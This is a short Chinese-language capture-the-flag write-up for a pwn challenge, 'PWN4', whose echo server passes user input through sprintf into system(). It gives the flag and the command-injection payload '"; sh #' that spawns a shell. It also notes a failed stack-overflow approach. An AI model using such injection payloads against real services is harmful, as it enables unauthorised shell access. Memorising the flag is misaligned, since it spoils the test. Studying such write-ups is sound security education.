# PWN4（pwn，1 分）

## 结论
`CTF2{5e0f4560-9d08-4415-8483-b69060d61716}`

得分点：命令注入（CWE-78）——echo server 把输入拼进 `system()` 命令，用 `"; sh #` 注入 `/bin/sh`。

## 环境与材料
- 目标：CTF2 靶机（SSL）
- 附件：pwn4.zip → `pwn4`（x86-64，PIE 关 / NX 开 / partial RELRO / canary，stripped）
- challenge_id：`2706a724-866a-4f37-8c74-afd4ea458a6c`

## 解题过程
### 1. 信息收集
菜单「2. echo server」→ `sub_400A04`：`char buf[64]; read(0,buf,0x40); sprintf(s,"echo \"%s\"",buf); system(s)`。`system@plt`=0x4006e0 被直接调用，输入可控。

### 2. 利用
payload = `b'"; sh #\x00'`：闭合 `echo` 双引号 + 分号注入 `/bin/sh` + `#` 注释掉 `sprintf` 追加的尾引号。

### 3. 取 flag
```
CTF2{5e0f4560-9d08-4415-8483-b69060d61716}
```

## 失败路线
- 预设「栈溢出 + canary 泄漏」：sprintf 虽可溢出，但溢出内容不可控且无 `puts(buf)`/`%p` 泄漏点；真正的路是命令注入。

## 复现
```bash
python challenges/PWN4/remote_host.py
```
